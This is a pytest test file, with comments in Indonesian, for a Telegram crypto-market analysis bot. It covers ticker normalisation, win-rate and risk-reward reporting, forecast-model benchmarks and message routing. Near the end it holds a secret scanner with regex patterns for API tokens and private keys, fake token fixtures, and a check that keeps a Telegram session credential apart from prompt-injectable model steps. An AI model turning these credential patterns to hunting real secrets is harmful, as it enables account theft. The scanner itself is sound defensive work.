# ------------------------------------ normalisasi ticker: satu aset, satu nama di rapor

def test_normalisasi_ticker_di_routing_bukan_di_brief():
    """Perbaikan lama menormalkan nama DI DALAM data_mentah_crypto, jadi hasilnya cuma
    variabel lokal: brief benar, tapi rapor.jsonl tetap mencatat "HYPERLIQUID".

    Akibatnya satu aset terpecah dua di rekam jejak — dan ekspektansi, alpha, serta
    tingkat menang dihitung dari kelompok yang salah. Normalisasi harus terjadi di titik
    nama itu DITETAPKAN, supaya brief, rapor, dan ingatan memakai nama yang sama."""
    s = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = s[s.index('if kind == "analisa":'):s.index("def ", s.index('if kind == "analisa":'))]
    assert "resolve_ticker" in blok, "normalisasi harus ada di jalur routing"
    assert blok.index("resolve_ticker") < blok.index("data_mentah_pasar"), \
        "harus SEBELUM simbol dipakai ke mana pun"


def test_rapor_tidak_punya_nama_proyek_panjang():
    """Penjaga data: ticker crypto praktis selalu <=6 huruf. Nama panjang di kolom `aset`
    berarti normalisasi bocor lagi, dan pengelompokan rekam jejaknya diam-diam salah."""
    import rapor as _r
    for e in _r._muat():
        if e.get("jenis") != "crypto":
            continue
        assert len(e.get("aset") or "") <= 6, (
            f"{e.get('aset')} terlihat seperti nama proyek, bukan ticker — "
            "entri lama perlu dinormalkan ulang")


def test_entri_yang_dinormalkan_menyimpan_nama_aslinya():
    """Migrasi data produksi harus bisa diaudit. `aset_asli` merekam apa yang benar-benar
    diketik user, sehingga penggantian nama tidak menghapus jejaknya."""
    import rapor as _r
    diubah = [e for e in _r._muat() if e.get("aset_asli")]
    for e in diubah:
        assert e["aset_asli"] != e["aset"]
        # id sengaja TIDAK ikut diubah: itu identifier stabil yang bisa dirujuk entri lain.
        assert e["aset_asli"] in e["id"], "id lama harus tetap utuh sebagai jejak"


def test_resolve_ticker_diingat_dalam_satu_run(monkeypatch):
    """Dipanggil di routing DAN di data_mentah_crypto. Tanpa memo, satu analisa menembak
    CoinGecko dua kali untuk pertanyaan yang sama."""
    import indicators as _ind
    _ind._TICKER_MEMO.clear()
    panggilan = []

    def palsu(url):
        panggilan.append(url)
        return {"coins": [{"symbol": "hype", "name": "Hyperliquid",
                           "id": "hyperliquid", "market_cap_rank": 10}]}

    monkeypatch.setattr(_ind, "http_json", palsu)
    a = _ind.resolve_ticker("hyperliquid")
    b = _ind.resolve_ticker("hyperliquid")
    assert a == b == ("HYPE", "hyperliquid", "Hyperliquid")
    assert len(panggilan) == 1, "panggilan kedua harus dilayani memo"


def test_menang_100_persen_tidak_boleh_berdiri_sendiri():
    """Bias survivorship yang nyata terjadi di rapor produksi: status hanya jadi final saat
    target atau invalidasi tersentuh, sehingga panggilan yang turun 25% tapi belum menyentuh
    invalidasi tetap MASIH_TERBUKA — dan tidak pernah masuk hitungan.

    Hasilnya tingkat menang membaca 100% sementara ada posisi terbuka yang dalam sekali
    merahnya. Itu persis angka menyenangkan-tapi-palsu yang rapor ini dibuat untuk mencegah.
    """
    import rapor as _r
    kelompok = ([{"status": "TARGET_KENA", "bias": "TAHAN",
                  "hasil_ikut_saran_persen": 5.0}] * 4
                + [{"status": "MASIH_TERBUKA", "bias": "TAHAN",
                    "hasil_ikut_saran_persen": -25.09}])
    h = _r._hitung(kelompok)
    assert h["menang_persen"] == 100.0, "status-nya memang semua final-menang"
    assert h["masih_terbuka"] == 1
    assert h["terbuka_terburuk_persen"] == -25.09
    assert h["menang_persen_jika_ditutup_sekarang"] == 80.0
    assert "Tingkat menang sebenarnya" in h["peringatan_terbuka"]


def test_peringatan_terbuka_diam_saat_kerugiannya_kecil():
    """Posisi terbuka yang turun 1% bukan kabar buruk yang perlu diteriakkan — peringatan
    yang selalu menyala berhenti dibaca."""
    import rapor as _r
    kelompok = ([{"status": "TARGET_KENA", "bias": "TAHAN", "hasil_ikut_saran_persen": 5.0}] * 4
                + [{"status": "MASIH_TERBUKA", "bias": "TAHAN",
                    "hasil_ikut_saran_persen": -1.2}])
    h = _r._hitung(kelompok)
    assert "peringatan_terbuka" not in h
    assert h["terbuka_terburuk_persen"] == -1.2, "angkanya tetap dilaporkan, tanpa alarm"


# --------------------------------- R:R: mengukur benar dulu, baru bisa diperbaiki

def test_rasio_dari_rata2_target_bukan_target_pertama():
    """Versi pertama memakai target[0] saja, dan itu keliru: rencananya BERTAHAP — sebagian
    posisi keluar di tiap target. Membandingkan target PERTAMA dengan stop PENUH adalah
    apel lawan jeruk, dan itu membuat panggilan HYPE terbaca 0,33 padahal di target
    terakhir 2,15."""
    r = _stat.imbalan_risiko(54.44, [57.5, 63.0, 74.5], 45.1)
    assert r["rasio_target_pertama"] < r["rasio_imbalan_risiko"] < r["rasio_target_terakhir"]
    assert r["jumlah_target"] == 3
    assert "porsi keluar per target tidak disebutkan" in r["dasar"], \
        "asumsi bobotnya harus disebut, bukan disembunyikan"
    # Satu target: tidak ada rata-rata yang perlu dijelaskan.
    satu = _stat.imbalan_risiko(100, [120], 90)
    assert satu["rasio_imbalan_risiko"] == 2.0 and "rasio_target_pertama" not in satu


def test_target_melawan_bias_ditandai_bukan_dihitung_sebagai_imbalan():
    """Panggilan SOL: bias KURANGI tapi target di ATAS harga. Menghitungnya sebagai
    'imbalan' membuat saran kurangi terlihat punya potensi untung dari harga NAIK —
    persis kebalikan dari sarannya sendiri."""
    r = _stat.imbalan_risiko(75.94, [77.3, 85.0], 58.3, bias="KURANGI")
    assert "arah_bertentangan" in r
    assert "DI ATAS harga" in r["arah_bertentangan"]
    # Bias naik dengan target di atas harga itu wajar — jangan ikut ditandai.
    assert "arah_bertentangan" not in _stat.imbalan_risiko(100, [120], 90, bias="AKUMULASI")


def test_tabel_kelayakan_menjawab_stop_mana_yang_masih_masuk_akal():
    """Mengubah aturan R:R dari imbauan jadi fakta yang bisa diperiksa: untuk tiap jarak
    invalidasi, target apa yang dibutuhkan dan seberapa sering gerakan sebesar itu terjadi."""
    import proyeksi as _p
    # Deret menanjak pelan: gerakan besar tidak pernah terjadi, jadi stop lebar mustahil.
    candles = [[i * 86400000, 100 + i * 0.1, 100 + i * 0.1, 100 + i * 0.1, 100 + i * 0.1, 0]
               for i in range(200)]
    k = _p.kelayakan(candles, candles[-1][4], 30, True)
    assert k["rasio_diwajibkan"] == 2.0
    assert k["jendela_riwayat"], "rentang riwayat wajib ikut — 0% bukan berarti mustahil"
    lebar = [b for b in k["baris"] if b["invalidasi_persen"] == -30]
    assert lebar and lebar[0]["target_dibutuhkan_persen"] == 60.0
    assert "TIDAK PERNAH TERJADI" in k["wajib_dibaca"]


def test_peringatan_rasio_menyala_pada_mayoritas_bukan_hanya_semua():
    """Versi pertama hanya menyala kalau SELURUH panggilan di bawah 1, sehingga satu
    panggilan bagus membuat delapan yang buruk lolos tanpa suara — dan justru saat mulai
    membaik peringatannya paling perlu."""
    import rapor as _r
    _DASAR = {"dihitung_dari": "rata-rata entry"}
    kelompok = ([{"status": "TARGET_KENA", "bias": "TAHAN", **_DASAR,
                   "rasio_imbalan_risiko": 0.5}] * 8
                + [{"status": "TARGET_KENA", "bias": "TAHAN", **_DASAR,
                   "rasio_imbalan_risiko": 2.5}] * 2)
    h = _r._hitung(kelompok)
    assert "8 dari 10" in h["peringatan_rasio"]
    assert "tabel kelayakan" in h["peringatan_rasio"], "arahkan ke alat yang memperbaikinya"
    # Mayoritas sehat -> diam.
    sehat = [{"status": "TARGET_KENA", "bias": "TAHAN", **_DASAR,
                   "rasio_imbalan_risiko": 2.0}] * 9 + \
            [{"status": "TARGET_KENA", "bias": "TAHAN", **_DASAR,
                   "rasio_imbalan_risiko": 0.5}]
    assert "peringatan_rasio" not in _r._hitung(sehat)


def test_tabel_kelayakan_yang_gagal_dilaporkan_bukan_dihilangkan():
    """Ditemukan saat menguji agent: tabel ini sempat HILANG dari brief tanpa jejak.

    Penyebabnya bukan bug kode — sumber OHLC dicoba berurutan sampai ada yang berhasil,
    dan sumber dengan riwayat lebih pendek daripada horizon membuat tabelnya mustahil
    dihitung. Tapi ia hilang DIAM-DIAM, sehingga blok yang absen tak bisa dibedakan dari
    blok yang lupa dimasukkan."""
    src = open(os.path.join(AKAR, "cloud", "proyeksi.py"), encoding="utf-8").read()
    blok = src[src.index("k = kelayakan(candles"):src.index("atas, bawah = level_struktural")]
    assert "else:" in blok, "kegagalan mengembalikan None harus punya cabangnya sendiri"
    assert "kelayakan_tidak_tersedia" in blok
    assert "jangan menebak" in blok

    import proyeksi as _p
    pendek = [[i * 86400000, 100, 100, 100, 100, 0] for i in range(40)]
    assert _p.kelayakan(pendek, 100, 60, True) is None, "riwayat < horizon harus None"


def test_script_sukses_tapi_kosong_tidak_dihitung_berhasil():
    """Ditemukan saat menguji agent: indicators.py melaporkan "semua sumber gagal" dan
    proyeksi.py mengembalikan tidak_tersedia, tapi blok kelengkapan tetap menulis
    "10 dari 10 sumber berhasil (100%)".

    Script bisa keluar dengan kode 0 dan keluaran cukup panjang sambil melaporkan bahwa
    datanya tidak ada. Menghitungnya sebagai berhasil membuat kelengkapan membaca 100%
    padahal dua sumber kosong — dan audit_keyakinan yang bersandar pada angka itu ikut
    tertipu."""
    bagian = ['[TEKNIKAL]\n{"tidak_tersedia": "semua sumber gagal"}',
              '[PROYEKSI (proyeksi.py)]\n{"tidak_tersedia": "candle kosong"}',
              '[SENTIMEN]\n{"skor": 55}']
    b = bot._blok_kelengkapan(10, ["etf.py: timeout"], bagian)
    assert "7 dari 10 sumber berisi data (70%)" in b
    assert "JALAN TAPI KOSONG" in b and "TEKNIKAL" in b
    assert "bukan sebagai netral" in b
    # Yang benar-benar berisi data tidak boleh ikut tertuduh.
    assert "SENTIMEN" not in b.split("JALAN TAPI KOSONG")[1].split("—")[0]


def test_audit_keyakinan_mengikuti_kata_kunci_yang_baru():
    """Pola regexnya harus ikut berubah bersama teks bloknya. Kalau tidak, auditnya diam
    total — dan diam itu tidak bisa dibedakan dari 'semuanya baik-baik saja'."""
    body = ("🧮 SKOR 72/100" + chr(10) + "BIAS: AKUMULASI" + chr(10)
            + "Harga $100" + chr(10) + "Invalidasi $90" + chr(10) + "Target: 130")
    # Tepat di ambang 70% sengaja TIDAK memicu — ambang harus punya sisi yang jelas.
    di_ambang = bot._blok_kelengkapan(10, [], ['[X]\n{"tidak_tersedia": "g"}'] * 3)
    assert bot.audit_keyakinan(di_ambang, body) is None

    tipis = bot._blok_kelengkapan(10, [], ['[X]\n{"tidak_tersedia": "g"}'] * 5)
    k = bot.audit_keyakinan(tipis, body)
    assert k and k["berhasil"] == 5 and k["persen"] == 50
    assert "5 dari 10 sumber" in bot.peringatan_audit("", "", "", None, None, k)


# ------------------------------- gaya kesimpulan: pemantauan vs rekomendasi transaksi

def test_mode_pantau_membedakan_memantau_dari_menimbang():
    """User tidak selalu berencana membeli. Kesimpulan bergaya "MASUK SEKARANG / TUNGGU
    DULU" salah alamat untuk pertanyaan pemantauan — ia menjawab pertanyaan yang tidak
    diajukan, dan memaksa pembacanya menolak saran yang tidak diminta dulu."""
    for t in ("update btc minggu ini", "bagaimana kondisi eth sekarang",
              "market update bitcoin", "apa yang terjadi dengan sol"):
        assert bot.mode_pantau(t), t
    # Kata 'update' yang disertai niat transaksi atau harga = pertanyaan RENCANA.
    # Salah membacanya berarti menahan jawaban yang justru diminta.
    for t in ("update btc, worth masuk di 75k?", "beli hype sekarang gimana",
              "analisa btc", "halo"):
        assert not bot.mode_pantau(t), t


def test_pantau_mempertahankan_kerangka_yang_dinilai_rapor():
    """Kalau kesimpulannya jadi naratif murni, rapor.py tidak menemukan BIAS maupun level —
    jawaban jenis ini tak pernah masuk jejak rekam, tak pernah terbukti benar atau salah,
    dan ekspektansi yang dibangun di atasnya jadi buta terhadap separuh keluaran."""
    bagian = ["[TEKNIKAL]\ndata"]
    bot._sisipkan_pantau(bagian, "update btc minggu ini")
    blok = bagian[0]
    assert blok.startswith("[GAYA KESIMPULAN: PEMANTAUAN]")
    assert "TETAP DITULIS seperti biasa" in blok
    for wajib in ("BIAS", "Harga", "Invalidasi", "Target"):
        assert wajib in blok, f"{wajib} harus disebut sebagai yang dipertahankan"
    assert "MASUK SEKARANG" in blok and "JANGAN memakai kata perintah" in blok


def test_pantau_melarang_kesan_tanpa_angka():
    """Gaya pemantauan mudah tergelincir jadi kesan: "relatif undervalued", "dekat bottom".
    Kalimat seperti itu terdengar seperti temuan padahal tidak bisa dibantah maupun diuji."""
    bagian = ["[X]\ndata"]
    bot._sisipkan_pantau(bagian, "kondisi btc gimana")
    assert "undervalued" in bagian[0] and "jangan berdiri sendiri sebagai kesan" in bagian[0]


def test_pantau_tidak_disisipkan_untuk_pertanyaan_transaksi():
    bagian = ["[X]\ndata"]
    bot._sisipkan_pantau(bagian, "worth masuk btc di 75000?")
    assert len(bagian) == 1 and not bagian[0].startswith("[GAYA")


# ------------------------- TimesFM: hasil uji, dijaga supaya tidak dicari ulang

import uji_timesfm as _tfm                                                  # noqa: E402

# Angka nyata dari run 32875244510, 25 Agu 2026, horizon 30 hari, konteks 512.
_HASIL_TIMESFM = [
    {"simbol": "BTC-USD", "metode": {
        "baserate": {"pinball": 1769.03, "cakupan_persen": 76.0},
        "gauss": {"pinball": 1602.16, "cakupan_persen": 80.0},
        "timesfm": {"pinball": 1782.79, "cakupan_persen": 76.9}}},
    {"simbol": "ETH-USD", "metode": {
        "baserate": {"pinball": 123.07, "cakupan_persen": 75.7},
        "gauss": {"pinball": 108.96, "cakupan_persen": 77.0},
        "timesfm": {"pinball": 117.57, "cakupan_persen": 73.8}}},
    {"simbol": "SOL-USD", "metode": {
        "baserate": {"pinball": 8.82, "cakupan_persen": 79.7},
        "gauss": {"pinball": 7.05, "cakupan_persen": 85.2},
        "timesfm": {"pinball": 7.48, "cakupan_persen": 73.8}}},
]


def test_timesfm_kalah_dari_jalan_acak_di_ketiga_aset():
    """Hasil uji nyata: model 200 juta parameter KALAH dari jalan acak +-1,28*sigma*akar(h)
    di BTC, ETH, dan SOL sekaligus, 6-11% lebih buruk pada pinball.

    Dijaga di sini supaya tidak dicari ulang berbulan-bulan lagi — dan supaya siapa pun
    yang tergoda memasangnya harus lebih dulu menjelaskan kenapa angka ini tidak berlaku.
    """
    v = _tfm.vonis(_HASIL_TIMESFM)
    assert v["menang_atas_pembanding_terbaik"] == []
    assert len(v["kalah_dari_pembanding_terbaik"]) == 3
    assert "jangan dipasang ke produksi" in v["kesimpulan"]
    for sim, r in v["rinci"].items():
        assert r["pembanding_terbaik"] == "gauss", sim
        assert r["selisih_persen"] > 0, f"{sim}: timesfm harus lebih buruk"


def test_vonis_harus_mengalahkan_kedua_pembanding():
    """Versi pertama hanya membandingkan terhadap baserate, sehingga menulis "layak
    dipertimbangkan" untuk model yang kalah dari jalan acak di SEMUA aset.

    Mengalahkan pembanding yang lemah bukan kemenangan kalau pembanding yang kuat ada di
    meja yang sama."""
    menang_separuh = [{"simbol": "X", "metode": {
        "baserate": {"pinball": 100.0, "cakupan_persen": 80},
        "gauss": {"pinball": 50.0, "cakupan_persen": 80},
        "timesfm": {"pinball": 90.0, "cakupan_persen": 80}}}]
    v = _tfm.vonis(menang_separuh)
    assert v["kalah_dari_pembanding_terbaik"] == ["X"], "unggul atas baserate saja tidak cukup"

    menang_penuh = [{"simbol": "Y", "metode": {
        "baserate": {"pinball": 100.0, "cakupan_persen": 80},
        "gauss": {"pinball": 50.0, "cakupan_persen": 80},
        "timesfm": {"pinball": 40.0, "cakupan_persen": 80}}}]
    assert _tfm.vonis(menang_penuh)["menang_atas_pembanding_terbaik"] == ["Y"]


def test_belum_diuji_tidak_dibaca_sebagai_kalah():
    """Menuduh tanpa bukti adalah kekeliruan yang harness ini justru dibangun untuk
    mencegah."""
    v = _tfm.vonis([{"simbol": "Z", "metode": {"baserate": {"pinball": 1.0}}}])
    assert v["tidak_diuji"] == ["Z"]
    assert "BELUM DIUJI" in v["kesimpulan"] and "BUKAN vonis kalah" in v["kesimpulan"]


# ------------------------- kalibrasi sebaran: p10 tidak berarti 1 dari 10

import uji_sebaran as _usb                                                  # noqa: E402


def test_sebaran_empiris_kalah_di_keenam_pengukuran():
    """Hasil uji walk-forward nyata (25 Agu 2026, horizon 60, 1.068 titik asal): metode
    sebaran empiris yang dipakai proyeksi.py kalah dari jalan acak asas pantulan di
    SELURUH enam pengukuran — tiga aset kali dua sisi.

    Tapi kalah pinball TIDAK berarti langsung diganti: cakupan gauss di sisi bawah justru
    LEBIH BURUK (65-67% vs 72-74%), dan sisi bawah itulah yang dipakai menetapkan
    invalidasi. Interval yang lebih tajam tapi lebih sering ditembus adalah pertukaran
    yang salah untuk batas risiko."""
    hasil = [{"simbol": "BTC-USD", "metode": {
        "baserate": {"puncak": {"pinball": 8.383, "cakupan_persen": 71.8},
                     "dasar": {"pinball": 3.849, "cakupan_persen": 73.6}},
        "gauss": {"puncak": {"pinball": 6.799, "cakupan_persen": 70.9},
                  "dasar": {"pinball": 3.773, "cakupan_persen": 67.3}}}}]
    v = _usb.vonis(hasil)
    assert v["baserate_kalah_di"] == ["BTC-USD/puncak", "BTC-USD/dasar"]
    assert v["rinci"]["BTC-USD/puncak"]["terbaik"] == "gauss"
    assert v["rinci"]["BTC-USD/puncak"]["selisih_persen"] > 20


def test_kalibrasi_terukur_ikut_ke_brief():
    """Cakupan sebenarnya ~72-80%, bukan 80% sebagaimana nama p10-p90 menyiratkan.
    Menyebut p10 tanpa menyebut ini membuat pembacanya mengira risikonya sudah terhitung
    penuh — padahal sisi bawah justru yang paling sering meleset."""
    src = open(os.path.join(AKAR, "cloud", "proyeksi.py"), encoding="utf-8").read()
    assert '"kalibrasi_terukur"' in src
    # Harus di field yang BERTAHAN --ringkas; "arti" dibuang _PANDUAN_STATIS.
    blok = src[src.index('keluar["kalibrasi_terukur"]'):src.index("atas, bawah = level_struktural")]
    assert '"wajib_dibaca"' in blok, "aturan keras tidak boleh di field yang dibuang --ringkas"
    assert '"arti":' not in blok
    t = open(os.path.join(AKAR, "cloud", "prompts", "analisa.md"), encoding="utf-8").read()
    assert "# KALIBRASI" in t and "meremehkan" in t


def test_bootstrap_menjepit_puncak_dan_dasar_di_nol():
    """Harga hari ke-0 adalah titik acuannya, jadi puncak minimal 0 dan dasar maksimal 0.
    Tanpa penjepitan, jendela yang bergerak satu arah menghasilkan "dasar" positif —
    mustahil menurut definisinya, dan diam-diam membuat risikonya terlihat nihil."""
    # numpy TIDAK dipasang di CI dan memang tidak dibutuhkan bot — hanya harness
    # evaluasi sekali jalan yang memakainya. Melewati tesnya lebih jujur daripada
    # menambah dependensi runtime demi satu tes yang tidak menyentuh jalur produksi.
    pytest.importorskip("numpy", reason="hanya dipakai harness evaluasi, bukan bot")
    naik = [100.0 * (1.01 ** i) for i in range(200)]
    r = _usb.ramal_bootstrap(naik, 30, lintasan=200)
    assert r["dasar"][0.9] <= 0.0, "dasar tidak boleh positif"
    assert r["puncak"][0.1] >= 0.0, "puncak tidak boleh negatif"


def test_gauss_asas_pantulan_masuk_akal():
    """Kuantil maksimum jalan acak: sigma*akar(T)*PPF((1+q)/2). Median maksimum harus
    POSITIF walau median harga penutupnya nol — itu inti asas pantulan, dan kalau
    terbalik seluruh pembandingnya tidak berarti."""
    datar = [100.0, 101.0, 99.0, 100.5, 99.5] * 40
    r = _usb.ramal_gauss(datar, 60)
    assert r["puncak"][0.5] > 0, "median puncak harus positif"
    assert r["dasar"][0.5] < 0, "median dasar harus negatif"
    assert r["puncak"][0.9] > r["puncak"][0.1] >= 0


# --------------------------- routing: koin di luar daftar 55 nama akhirnya dapat brief

def test_koin_di_luar_daftar_tetap_dapat_brief():
    """Bug yang ditemukan saat memantau run produksi nyata: "bagaimana performa aster untuk
    seminggu kedepan" diklasifikasikan RINGAN, tidak ada brief sama sekali, dan SELURUH data
    yang dikumpulkan bot ini tidak ikut menjawab.

    _TICKER_UMUM cuma 55 nama. ASTER, HYPE, dan SKYAI tidak ada di dalamnya padahal
    ketiganya sudah pernah dianalisa dan tercatat di rapor.jsonl — mereka hanya lolos lewat
    perintah "analisa X" yang memakai jenis_aset."""
    # Suite ini hermetis (jaringan diblokir), jadi memo resolve_ticker diisi lebih dulu.
    # Yang diuji tetap jalur kodenya yang sebenarnya — resolve_ticker memeriksa memo
    # sebelum menyentuh jaringan.
    import indicators as _ind
    _ind._TICKER_MEMO.update({
        "aster": ("ASTER", "aster-2", "Aster"),
        "hype": ("HYPE", "hyperliquid", "Hyperliquid"),
        "skyai": ("SKYAI", "skyai", "SkyAI"),
    })
    for teks, harap in (("bagaimana performa aster untuk seminggu kedepan", "ASTER"),
                        ("performa hype seminggu kedepan", "HYPE"),
                        ("kondisi skyai sekarang", "SKYAI"),
                        ("update aster", "ASTER")):
        assert bot.aset_dari_pesan(teks, dalam=True)[1] == harap, teks
    # Kosakata yang dulu bocor: "performa" dan "kedepan" tanpa spasi.
    assert bot.pesan_pasar("bagaimana performa aster untuk seminggu kedepan")
    assert bot._MINTA_PROYEKSI.search("performa hype seminggu kedepan")


def test_pencarian_dalam_hanya_saat_diminta():
    """pesan_pasar() memanggil aset_dari_pesan untuk SETIAP pesan termasuk sapaan.
    Pencarian jaringan di sana berarti tiap "halo" menembak CoinGecko."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert "def aset_dari_pesan(teks, dalam=False):" in src, "default harus dangkal"
    assert src.count("aset_dari_pesan(text, dalam=True)") == 1, \
        "hanya pengumpul data yang boleh mencari dalam"
    # Jalur klasifikasi TIDAK boleh memintanya.
    blok = src[src.index("def pesan_pasar("):src.index("def pesan_pasar(") + 1500]
    assert "dalam=True" not in blok


def test_potongan_kata_tidak_pernah_jadi_koin():
    """Pemindaian [A-Za-z]{2,6} TANPA batas kata memotong "bagaimana" jadi "bagaim"+"ana",
    dan ANA adalah koin sungguhan. Ini kelas kesalahan yang sama dengan "sekaraNG" yang
    dulu dibaca sebagai saham NG — pencarian dangkal aman karena daftarnya tertutup,
    tapi pencarian dalam bertanya ke CoinGecko."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = src[src.index("PENCARIAN DALAM"):src.index("PENCARIAN DALAM") + 3000]
    assert 'findall(r"' + chr(92) + 'b[A-Za-z]{3,6}' in blok, "harus memakai batas kata"
    # ANA sengaja DIISI ke memo: kalau batas katanya bocor, "bagaimana" akan terpotong
    # jadi "ana" dan tes ini menangkapnya. Tanpa memo, tes lulus hanya karena jaringan
    # diblokir — lulus karena alasan yang salah.
    import indicators as _ind
    _ind._TICKER_MEMO["ana"] = ("ANA", "nirvana", "Nirvana")
    for teks in ("bagaimana kabarnya", "kenapa begitu ya", "sekarang gimana"):
        assert bot.aset_dari_pesan(teks, dalam=True) == (None, None), teks


def test_sapaan_tidak_berubah_jadi_analisa_aset():
    """HALO, PING, dan OKE semuanya nama koin sungguhan di CoinGecko. Tanpa penjagaan,
    "halo" mengembalikan analisa aset."""
    for teks in ("halo", "hai pagi", "oke sip", "makasih ya", "ada update?",
                 "kondisi pasar gimana", "apa itu funding rate"):
        assert bot.aset_dari_pesan(teks, dalam=True) == (None, None), teks
    assert "HALO" in bot._KATA_UMUM_BUKAN_KOIN


def test_label_kesimpulan_seragam_tanpa_kata_spot():
    """User bertanya "apakah ada informasi menarik soal koin eden" — pertanyaan informasi —
    dan menerima blok berjudul "KESIMPULAN SPOT". Labelnya menjanjikan jenis jawaban yang
    tidak diminta.

    analisa_pasar.md sudah lama memakai "KESIMPULAN" saja; hanya jalur crypto yang
    menyimpang. Keseragaman ini juga menjaga pemotong balasan di bot_oneshot yang
    membelah teks pada penanda tersebut."""
    for nama in ("analisa.md", "analisa_pasar.md", "chat.md", "foto.md"):
        t = open(os.path.join(AKAR, "cloud", "prompts", nama), encoding="utf-8").read()
        assert "KESIMPULAN SPOT" not in t, nama
        assert "KESIMPULAN POSISI" not in t, nama
        assert "KESIMPULAN" in t, nama
    # Pemotong balasan harus tetap mengenalinya.
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert "KESIMPULAN" in src


# ------------------------------------------------ penjaga: rahasia nyata tidak boleh masuk repo

# Nilai yang BOLEH ada: fixture berpola contoh, dan satu id koin CoinGecko yang kebetulan
# menyerupai kunci OpenAI. Daftarnya sengaja EKSPLISIT — heuristik "kelihatan palsu" adalah
# cara paling mudah meloloskan yang asli.
_RAHASIA_DIIZINKAN = {
    "1234567890:AbCdEfGhIjKlMnOpQrStUvWxYz012345",
    "1234567890:AbCdEfGhIjKlMnOpQrStUvWxYz01234",   # fixture pemindai (satu huruf lebih pendek)
    "ghp_AbCdEfGhIjKlMnOpQrStUvWxYz0123456",
    "sk-proj-AbCdEfGhIjKlMnOpQrStUvWx",
}

# TANPA \b di depan pola token Telegram. Token hampir selalu ditulis menempel setelah "bot"
# di URL API ("api.telegram.org/bot<TOKEN>/sendMessage"), dan "t" diikuti angka BUKAN batas
# kata — sehingga \b membuat pemindainya buta persis pada bentuk yang paling sering dipakai.
# Kekeliruan itu benar-benar terjadi saat menyapu riwayat: hasilnya "0 token" padahal ada.
_POLA_RAHASIA = (
    ("token Telegram", r"\d{8,10}:[A-Za-z0-9_-]{30,}"),
    ("GitHub PAT", r"(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{30,}"),
    ("GitHub fine-grained", r"github_pat_[A-Za-z0-9_]{50,}"),
    # Badan kunci OpenAI asli alfanumerik TANPA tanda hubung. Pola longgar
    # ("sk-[A-Za-z0-9_-]+") mencocokkan slug URL seperti
    # "monitoring-risk-across-the-financial-system" dan id koin
    # "sk-hynix-backpack-securities" — dua positif palsu yang benar-benar muncul.
    ("OpenAI", r"sk-(?:proj-)?[A-Za-z0-9]{20,}"),
    ("Anthropic", r"sk-ant-[A-Za-z0-9_-]{20,}"),
    ("AWS", r"AKIA[0-9A-Z]{16}"),
    ("Slack", r"xox[baprs]-[A-Za-z0-9-]{10,}"),
    ("kunci privat", r"BEGIN (?:RSA |EC |OPENSSH |PGP )?PRIVATE KEY"),
    ("Google API", r"AIza[0-9A-Za-z_-]{35}"),
)


def test_tidak_ada_rahasia_nyata_di_repo():
    """Token bot Telegram ASLI pernah lolos ke sini sebagai fixture tes dan terbuka 16 hari
    sebelum pemindai GitHub menemukannya. Token bisa dicabut; yang sudah masuk riwayat git
    tidak bisa ditarik kembali.

    Penjaga ini menyapu seluruh berkas yang dilacak git. Nilai yang boleh ada didaftar
    EKSPLISIT — bukan ditebak dari bentuknya."""
    import subprocess
    keluar = subprocess.run(["git", "ls-files"], cwd=AKAR, capture_output=True,
                            text=True, encoding="utf-8", errors="replace")
    temuan = []
    for jalur in keluar.stdout.splitlines():
        p = os.path.join(AKAR, jalur)
        if not os.path.isfile(p):
            continue
        try:
            with open(p, encoding="utf-8", errors="ignore") as f:
                isi = f.read()
        except OSError:
            continue
        for label, pola in _POLA_RAHASIA:
            for m in re.finditer(pola, isi):
                if m.group(0) not in _RAHASIA_DIIZINKAN:
                    # Nilainya TIDAK dicetak — pesan gagal pun tidak boleh membocorkannya.
                    temuan.append(f"{jalur}: {label} ({len(m.group(0))} karakter)")
    assert not temuan, "rahasia nyata di repo:\n  " + "\n  ".join(temuan)


def test_pemindai_rahasia_menangkap_bentuk_yang_menempel():
    """Regresi pada penjagaannya sendiri: pola dengan \b di depan gagal mengenali token
    yang ditulis "bot<TOKEN>" — bentuk yang justru paling sering dipakai."""
    pola = dict(_POLA_RAHASIA)["token Telegram"]
    assert re.search(pola, "api.telegram.org/bot1234567890:AbCdEfGhIjKlMnOpQrStUvWxYz01234/x")
    assert re.search(pola, "gagal auth: bot1234567890:AbCdEfGhIjKlMnOpQrStUvWxYz01234")


# ------------------------------------------- riset grup Telegram (session terpisah)

import tgbaca as _tg                                                        # noqa: E402


def test_pemicu_riset_telegram_butuh_tempat_dan_niat():
    """Membaca grup itu mahal dan menyentuh data orang lain, jadi ambangnya tinggi:
    menyebut telegram/grup saja tidak cukup. "kirim hasilnya ke telegram" dan "grup ini
    ramai ya" bukan permintaan riset."""
    for t in ("carikan informasi menarik dari telegram saya", "ada apa di tele hari ini",
              "rangkum telegram 24 jam terakhir", "ada lowongan web3 di telegram?"):
        assert bot.minta_telegram(t), t
    # "grup" dan "channel" SENGAJA tidak memicu: kata-kata itu terlalu sering muncul di
    # pertanyaan yang tidak ada hubungannya, dan membaca grup pribadi user karena salah
    # tangkap jauh lebih buruk daripada sesekali harus menyebut kata pemicunya.
    for t in ("ada apa di grup hari ini", "rangkum grup 24 jam", "grup ini ramai ya",
              "kirim hasilnya ke telegram", "analisa btc", "halo"):
        assert not bot.minta_telegram(t), t
    # Batas kata: tanpa itu "telepon" dan "televisi" ikut cocok dengan "tele".
    for t in ("cek telepon saya", "acara di televisi"):
        assert not bot.minta_telegram(t), t


def test_session_hanya_di_step_pembaca():
    """Session Telegram memberi AKSES PENUH ke akun — tidak ada versi read-only, dan
    mencabutnya mengakhiri semua sesi di semua perangkat. Menaruhnya di step yang
    menjalankan model berarti injeksi prompt dari isi grup berada di lingkungan yang sama
    dengan kredensialnya."""
    wf = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"), encoding="utf-8").read()
    baris = wf.split(chr(10))
    tetap = [i for i, l in enumerate(baris)
             if re.match(r"\s*TELEGRAM_SESSION\s*:", l) and not l.strip().startswith("#")]
    assert len(tetap) == 1, "TELEGRAM_SESSION harus ditetapkan tepat sekali"
    # Step pemiliknya harus si pembaca, bukan step analisa.
    for i in range(tetap[0], 0, -1):
        m = re.match(r"\s*- name: (.+)", baris[i - 1])
        if m:
            assert "Baca grup Telegram" in m.group(1), m.group(1)
            break
